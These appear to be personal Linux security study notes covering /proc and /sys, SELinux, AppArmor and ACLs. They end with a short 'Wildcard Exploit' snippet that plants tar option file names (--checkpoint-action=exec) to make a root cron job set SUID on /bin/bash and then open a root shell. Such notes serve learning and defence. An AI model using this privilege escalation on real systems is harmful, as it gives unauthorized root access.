# Host Security
- https://www.open-scap.org/getting-started/

# Live OS
- https://tails.boum.org/

# Partitions
- https://www.landoflinux.com/linux_procfs_sysfs.html

Commands:
- `df -ahT`
- `fdisk -l`
- `man proc`

Modern Linux distributions include a `/sys` directory as a virtual filesystem (_sysfs_, comparable to `/proc`, which is a _procfs_), which stores and allows modification of the devices connected to the system, whereas many traditional UNIX and Unix-like operating systems use `/sys` as a symbolic link to the kernel source tree.

sysfs is a ram-based filesystem, it provides a means to export kernel data structures, their attributes, and the linkages between them to userspace.

#### Proc
-   **/proc/cpuinfo** : **CPU** Information
-   **/proc/filesystems** : File-system **Information** being used currently.
-   **/proc/interrupts** : Information about the current **interrupts** being utilised currently.
-   **/proc/ioports** : Contains all the **Input**/**Output** addresses used by devices on the server.
-   **/proc/meminfo** : **Memory Usages** Information.
-   **/proc/modules** : Currently using **kernel** module.
-   **/proc/mount** : Mounted **File-system** Information.
-   **/proc/stat** : Detailed **Statistics** of the current System.
-   **/proc/swaps** : **Swap** File Information.

# Mandatory Access Control (MAC)
Discretionary Access Control (DAC) - With DAC, files and processes have owners. You can have the user own a file, a group own a file, or other, which can be anyone else. Users have the ability to change permissions on their own files.

But on MAC systems like SELinux, there is administratively set policy around access. Even if the DAC settings on your home directory are changed, an SELinux policy in place to prevent another user or process from accessing the directory will keep the system safe. 

- SELinux = Redhat Based
- AppArmor = Ubuntu, Debian, Suse

## SELINUX
- https://www.redhat.com/en/topics/linux/what-is-selinux
- https://github.com/SELinuxProject/selinux-notebook


## AppArmor
`aa-status`

## ACL
- `getfacl`
    - `setfacl -m g:students:rwx file`
- `setfacl`


# GRUB


# PAM


# Wildcard Exploit
https://www.davila.me/menu/vulnerability-methods/wildcard-injection
```sh
echo "chmod +s /bin/bash" > exploit.sh
touch ./"--checkpoint=1"
touch ./"--checkpoint-action=exec=bash exploit.sh"

# remove comment in root crontab
bash -p
whoami
```